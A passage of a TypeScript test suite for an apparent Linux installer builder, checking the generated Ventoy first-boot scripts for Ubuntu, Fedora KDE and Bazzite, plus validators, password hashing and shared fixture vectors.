  assert.ok(ubScript.includes("debconf-set-selections"));
  assert.ok(ubScript.includes("10-goforlinux-input"));
  assert.ok(ubScript.includes("20-goforlinux-layout"));
  assert.ok(ubScript.includes("AutomaticLoginEnable=true"));
  assert.ok(ubScript.includes("socks5h://192.168.1.2:1080"));
  assert.ok(ubScript.includes("goforlinux-wifi.nmconnection"));
  assert.ok(ubScript.includes("PasswordAuthentication no"));
  // Verify Flatpak uses `if ! flatpak install ...; then` rather than broken `|| ... &&`
  assert.ok(ubScript.includes("if ! flatpak install --system -y --noninteractive flathub 'org.videolan.VLC'; then"));
  assert.ok(!ubScript.includes("|| flatpak remote-modify"));

  // 2) Fedora KDE 45: RPM Fusion setup, official .rpm URLs, resilient per-package fallback, Fcitx5 Wayland kwinrc, SDDM/plasmalogin autologin, xlayouts variant
  const fedBundle = await buildBrowserVentoyBundleZip({
    catalog: enriched,
    distroId: "fedora-kde-45",
    includeLiveEntry: true,
    displayName: "Sam",
    username: "sam",
    plainPassword: "FedoraPassword2026!",
    hostname: "sam-fedora",
    autoLogin: true,
    localization: {
      locale: "zh_CN.UTF-8",
      timezone: "Asia/Shanghai",
      keyboard_layout: "us",
      keyboard_variant: "intl",
      region_profile: "cn",
    },
    experience: {
      ime_preset: "pinyin",
      cjk_font_tuning: true,
      auto_gpu_driver: true,
      multimedia_codecs: true,
      gaming_ready: true,
      windows_like_desktop: true,
      dev_toolchain: false,
      container_runtime: "podman_rootless",
    },
    software: {
      preset_ids: [],
      curated_ids: ["steam", "chrome", "vscode"],
      flatpak_ids: ["com.discordapp.Discord"],
    },
  });
  const fedZipText = new TextDecoder("utf-8", { fatal: false }).decode(fedBundle.zipBytes);
  assert.ok(fedZipText.includes("keyboard --xlayouts='us (intl)'"));
  const fedB64 = fedZipText.match(/printf '%s' '([A-Za-z0-9+/=]+)' \| base64 -d >\/usr\/local\/lib\/goforlinux\/ventoy-firstboot\.sh/)!;
  assert.ok(fedB64);
  const fedScript = Buffer.from(fedB64[1], "base64").toString("utf-8");
  execFileSync("bash", ["-n"], { input: fedScript });

  assert.ok(fedScript.includes("rpmfusion-free-release-"));
  assert.ok(fedScript.includes("rpmfusion-nonfree-release-"));
  assert.ok(fedScript.includes("google-chrome-stable_current_x86_64.rpm"));
  assert.ok(fedScript.includes("os=linux-rpm-x64"));
  assert.ok(fedScript.includes("for p in "));
  assert.ok(fedScript.includes("org.fcitx.Fcitx5.desktop"));
  assert.ok(fedScript.includes("50-goforlinux-autologin.conf"));
  assert.ok(fedScript.includes("plasmalogin.conf.d"));

  // 3) mockBridge.previewPayload dynamically reflects selected software, mirrors, Wi-Fi, SSH & Bazzite inst.updates
  const bazzitePreview = await mockBridge.previewPayload({
    schema_version: 1,
    target: {
      distro_id: "bazzite-nvidia",
      safety_mode: "interactive_storage",
      include_live_entry: true,
    },
    identity: {
      display_name: "Gamer",
      username: "gamer",
      password_sha512: await sha512Crypt("testpass123"),
      hostname: "bazzite-box",
      auto_login: true,
      ssh_authorized_keys: [ed25519],
      enable_ssh_server: true,
    },
    localization: {
      locale: "zh_CN.UTF-8",
      timezone: "Asia/Shanghai",
      keyboard_layout: "us",
      keyboard_variant: "dvorak",
      region_profile: "cn",
    },
    network: {
      wifi: {
        ssid: "RoomWiFi",
        psk: "superSecretWifi123",
        security: "wpa_psk",
        hidden: false,
        inherited_from_windows: false,
      },
      proxy: {
        mode: "none",
        http_url: null,
        https_url: null,
        no_proxy: "localhost",
      },
    },
    mirrors: { iso: [], pkg: [], rpmfusion: [], flathub: [] },
    experience: {
      ime_preset: "pinyin",
      cjk_font_tuning: true,
      auto_gpu_driver: true,
      multimedia_codecs: true,
      gaming_ready: true,
      windows_like_desktop: true,
      dev_toolchain: true,
      container_runtime: "docker",
      dotfiles_repo: "https://github.com/gamer/dotfiles",
    },
    software: {
      preset_ids: ["everyday"],
      curated_ids: ["vscode"],
      flatpak_ids: ["com.discordapp.Discord"],
    },
    output: {
      mode: "usb_uefi",
      iso_source: { kind: "download", local_path: null },
      target_disk_id: null,
    },
  });

  assert.ok(
    bazzitePreview.grub_cfg_preview.includes(
      "inst.updates=hd:LABEL=GOFORLINUX:/gfl/updates-safe.img",
    ),
  );
  assert.ok(bazzitePreview.primary_manifest_preview.includes("com.visualstudio.code"));
  assert.ok(bazzitePreview.primary_manifest_preview.includes("com.discordapp.Discord"));
  assert.ok(bazzitePreview.primary_manifest_preview.includes("https://github.com/gamer/dotfiles"));
  assert.ok(bazzitePreview.primary_manifest_preview.includes("keyboard --xlayouts='us (dvorak)'"));
  assert.ok(!bazzitePreview.primary_manifest_preview.includes("superSecretWifi123"));
  assert.ok(bazzitePreview.overlay_paths.includes("gfl/payload/goforlinux-wifi.nmconnection"));
});

import {
  RESERVED_USERNAMES,
  isValidHostname,
  isValidProxyUrl,
  isValidTimezone,
  isValidUsernameFormat,
} from "../src/lib/validation.ts";
import {
  collectSelectedSoftware,
  computeVentoyProfileSlug,
} from "../src/lib/ventoyBundleZip.ts";

test("P1 Cross-Stack Golden Equivalence Contract (tests/fixtures/cross-stack-vectors.json)", async () => {
  const vectorsPath = path.join(
    repoRoot,
    "tests/fixtures/cross-stack-vectors.json",
  );
  const vecs = JSON.parse(fs.readFileSync(vectorsPath, "utf-8"));
  const enriched = enrichBundledCatalog(CATALOG);

  // 1) Enriched catalog parity
  assert.deepEqual(
    enriched.distros.map((d) => d.id),
    vecs.expected_distro_ids,
  );
  assert.deepEqual(
    Object.keys(enriched.mirror_pools).sort(),
    vecs.expected_mirror_pools,
  );
  assert.deepEqual(
    enriched.curated_apps.map((a) => a.id),
    vecs.expected_curated_app_ids,
  );
  for (const distro of enriched.distros) {
    assert.ok(distro.togo, `missing togo spec on ${distro.id}`);
    for (const locale of ["en", "zh-CN", "ja-JP", "ko-KR"]) {
      assert.ok(distro.scene_badge_i18n[locale]?.length > 0);
      assert.ok(distro.summary_i18n[locale]?.length > 0);
    }
  }

  // 2) SHA-512 crypt deterministic vector parity
  for (const cv of vecs.sha512_crypt_vectors) {
    const out = await sha512Crypt(cv.password, cv.salt);
    assert.match(out, /^\$6\$[./0-9A-Za-z]{1,16}\$[./0-9A-Za-z]{86}$/);
    if (cv.expected) {
      assert.equal(out, cv.expected);
    }
  }

  // 3) Validation vectors parity
  for (const v of vecs.validation_vectors.usernames) {
    const ok = isValidUsernameFormat(v.input) && !RESERVED_USERNAMES.has(v.input);
    assert.equal(ok, v.valid, `username vector mismatch: ${v.input}`);
  }
  for (const v of vecs.validation_vectors.hostnames) {
    assert.equal(isValidHostname(v.input), v.valid, `hostname vector mismatch: ${v.input}`);
  }
  for (const v of vecs.validation_vectors.timezones) {
    assert.equal(isValidTimezone(v.input), v.valid, `timezone vector mismatch: ${v.input}`);
  }
  for (const v of vecs.validation_vectors.ssh_keys) {
    assert.equal(isValidSshPublicKey(v.input), v.valid, `ssh_key vector mismatch: ${v.input}`);
  }
  for (const v of vecs.validation_vectors.proxy_urls) {
    assert.equal(isValidProxyUrl(v.input), v.valid, `proxy_url vector mismatch: ${v.input}`);
  }
  for (const v of vecs.validation_vectors.dotfiles_urls) {
    assert.equal(isValidDotfilesRepoUrl(v.input), v.valid, `dotfiles_url vector mismatch: ${v.input}`);
  }

  // 4) Ventoy profile slug parity
  for (const sv of vecs.ventoy_slug_vectors) {
    assert.equal(
      computeVentoyProfileSlug(sv.username, sv.hostname),
      sv.expected,
      `ventoy slug mismatch for (${sv.username}, ${sv.hostname})`,
    );
  }

  // 5) Software resolution parity across Ubuntu, Fedora & Bazzite
  for (const swVec of vecs.software_resolution_vectors) {
    const distro = enriched.distros.find((d) => d.id === swVec.distro_id)!;
    const res = collectSelectedSoftware(enriched, distro, {
      preset_ids: swVec.preset_ids,
      curated_ids: swVec.curated_ids,
      flatpak_ids: swVec.flatpak_ids,
    });
    assert.deepEqual(res.aptPkgs, swVec.expected_apt_pkgs);
    assert.deepEqual(res.dnfPkgs, swVec.expected_dnf_pkgs);
    assert.deepEqual(
      res.directDebUrls.map((d) => d.id),
      swVec.expected_direct_deb_ids,
    );
    assert.deepEqual(
      res.directRpmUrls.map((d) => d.id),
      swVec.expected_direct_rpm_ids,
    );
    assert.equal(res.dnfNeedsRpmfusion, swVec.expected_needs_rpmfusion);
    assert.equal(res.enablesGamingReady, swVec.expected_gaming_ready);
    assert.deepEqual(res.flatpakIds, swVec.expected_flatpaks);
  }

  // 6) GflRecipe #r= and goforlinux:// roundtrip parity
  const validated = validateRecipe(vecs.recipe_roundtrip, enriched);
  const hash = encodeRecipeShareHash(validated);
  const deep = encodeRecipeDeepLink(validated);
  assert.deepEqual(decodeRecipeShareInput(hash, enriched), validated);
  assert.deepEqual(decodeRecipeShareInput(deep, enriched), validated);
});
